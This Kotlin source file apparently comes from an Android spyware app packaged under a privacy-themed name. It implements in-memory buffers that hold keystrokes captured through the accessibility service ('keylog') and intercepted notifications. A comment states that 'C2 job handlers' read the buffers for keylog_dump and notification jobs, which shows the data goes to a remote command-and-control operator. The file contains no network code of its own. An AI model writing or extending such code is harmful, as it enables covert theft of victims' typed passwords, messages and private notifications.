package com.anon.privacy.service

import java.util.concurrent.ConcurrentLinkedQueue

/**
 * Shared, thread-safe in-memory buffers for the accessibility (keylog) and
 * notification listener services. Both services run as separate Android
 * components instantiated by the system, so they cannot be Hilt-injected.
 * NativeHost delegates its dump methods here, and the C2 job handlers
 * (keylog_dump / notifications) read from here via NativeHost.
 */
object ServiceBuffers {

    private val maxEntries = 500

    private val keylogEntries = ConcurrentLinkedQueue<String>()
    private val notificationEntries = ConcurrentLinkedQueue<String>()

    fun appendKeylog(entry: String) {
        keylogEntries.add(entry)
        while (keylogEntries.size > maxEntries) {
            keylogEntries.poll()
        }
    }

    fun appendNotification(entry: String) {
        notificationEntries.add(entry)
        while (notificationEntries.size > maxEntries) {
            notificationEntries.poll()
        }
    }

    fun getKeylogText(): String = keylogEntries.joinToString("\n")

    fun getKeylogLength(): Int {
        var length = 0
        var first = true
        for (entry in keylogEntries) {
            if (!first) length += 1 // "\n" separator used by getKeylogText()
            length += entry.length
            first = false
        }
        return length
    }

    fun getNotificationBuffer(): String = notificationEntries.joinToString("\n")

    fun getNotificationCount(): Int = notificationEntries.size

    fun clearKeylog() {
        keylogEntries.clear()
    }

    fun clearNotifications() {
        notificationEntries.clear()
    }
}
